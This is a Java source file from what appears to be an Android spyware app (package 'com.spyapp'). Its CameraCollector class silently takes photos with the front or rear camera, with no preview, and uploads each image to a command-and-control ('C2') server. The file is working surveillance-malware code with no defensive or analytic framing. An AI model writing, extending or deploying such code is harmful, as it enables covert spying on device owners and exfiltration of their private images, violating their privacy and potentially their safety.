package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.graphics.ImageFormat;
import android.hardware.camera2.*;
import android.media.Image;
import android.media.ImageReader;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import java.io.File;
import java.io.FileOutputStream;
import java.nio.ByteBuffer;

/**
 * Camera Collector
 * Silent background photo capture using Camera2 API (front and rear)
 */
public class CameraCollector {
    
    private static final String TAG = "CameraCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private final CameraManager cameraManager;
    private HandlerThread backgroundThread;
    private Handler backgroundHandler;
    
    public CameraCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
        this.cameraManager = (CameraManager) context.getSystemService(Context.CAMERA_SERVICE);
    }
    
    /**
     * Captures photo silently without preview
     * @param useFrontCamera true for front camera, false for rear
     */
    public void capturePhoto(boolean useFrontCamera) {
        if (!checkPermissions()) {
            Log.w(TAG, "Camera permissions not granted");
            return;
        }
        
        startBackgroundThread();
        
        try {
            String cameraId = getCameraId(useFrontCamera);
            if (cameraId == null) {
                Log.e(TAG, "No camera found");
                return;
            }
            
            cameraManager.openCamera(cameraId, new CameraDevice.StateCallback() {
                @Override
                public void onOpened(CameraDevice camera) {
                    takePicture(camera, useFrontCamera);
                }
                
                @Override
                public void onDisconnected(CameraDevice camera) {
                    camera.close();
                    stopBackgroundThread();
                }
                
                @Override
                public void onError(CameraDevice camera, int error) {
                    Log.e(TAG, "Camera error: " + error);
                    camera.close();
                    stopBackgroundThread();
                }
            }, backgroundHandler);
            
        } catch (SecurityException e) {
            Log.e(TAG, "Permission denied during camera access", e);
            stopBackgroundThread();
        } catch (Exception e) {
            Log.e(TAG, "Failed to capture photo", e);
            stopBackgroundThread();
        }
    }
    
    private void takePicture(CameraDevice camera, boolean isFront) {
        try {
            ImageReader reader = ImageReader.newInstance(1920, 1080, ImageFormat.JPEG, 1);
            
            reader.setOnImageAvailableListener(imageReader -> {
                Image image = null;
                try {
                    image = imageReader.acquireLatestImage();
                    ByteBuffer buffer = image.getPlanes()[0].getBuffer();
                    byte[] bytes = new byte[buffer.capacity()];
                    buffer.get(bytes);
                    
                    // Save to file
                    File photoFile = new File(context.getExternalFilesDir(null), 
                        "photo_" + (isFront ? "front_" : "back_") + System.currentTimeMillis() + ".jpg");
                    
                    FileOutputStream output = new FileOutputStream(photoFile);
                    output.write(bytes);
                    output.close();
                    
                    // Upload to C2
                    c2Manager.uploadFile(photoFile, "photos");
                    Log.d(TAG, "Photo captured and uploaded: " + photoFile.getName());
                    
                } catch (Exception e) {
                    Log.e(TAG, "Failed to save photo", e);
                } finally {
                    if (image != null) {
                        image.close();
                    }
                    imageReader.close();
                    camera.close();
                    stopBackgroundThread();
                }
            }, backgroundHandler);
            
            CaptureRequest.Builder captureBuilder = camera.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE);
            captureBuilder.addTarget(reader.getSurface());
            captureBuilder.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO);
            
            CameraCaptureSession.StateCallback sessionCallback = new CameraCaptureSession.StateCallback() {
                @Override
                public void onConfigured(CameraCaptureSession session) {
                    try {
                        session.capture(captureBuilder.build(), null, backgroundHandler);
                    } catch (Exception e) {
                        Log.e(TAG, "Failed to capture", e);
                    }
                }
                
                @Override
                public void onConfigureFailed(CameraCaptureSession session) {
                    Log.e(TAG, "Camera configuration failed");
                    camera.close();
                    stopBackgroundThread();
                }
            };
            
            camera.createCaptureSession(
                java.util.Collections.singletonList(reader.getSurface()),
                sessionCallback,
                backgroundHandler
            );
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to take picture", e);
            camera.close();
            stopBackgroundThread();
        }
    }
    
    private String getCameraId(boolean useFrontCamera) {
        try {
            for (String cameraId : cameraManager.getCameraIdList()) {
                CameraCharacteristics characteristics = cameraManager.getCameraCharacteristics(cameraId);
                Integer facing = characteristics.get(CameraCharacteristics.LENS_FACING);
                
                if (facing != null) {
                    if (useFrontCamera && facing == CameraCharacteristics.LENS_FACING_FRONT) {
                        return cameraId;
                    } else if (!useFrontCamera && facing == CameraCharacteristics.LENS_FACING_BACK) {
                        return cameraId;
                    }
                }
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to get camera ID", e);
        }
        return null;
    }
    
    private void startBackgroundThread() {
        backgroundThread = new HandlerThread("CameraBackground");
        backgroundThread.start();
        backgroundHandler = new Handler(backgroundThread.getLooper());
    }
    
    private void stopBackgroundThread() {
        if (backgroundThread != null) {
            backgroundThread.quitSafely();
            try {
                backgroundThread.join();
                backgroundThread = null;
                backgroundHandler = null;
            } catch (InterruptedException e) {
                Log.e(TAG, "Background thread interrupted", e);
            }
        }
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.CAMERA) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
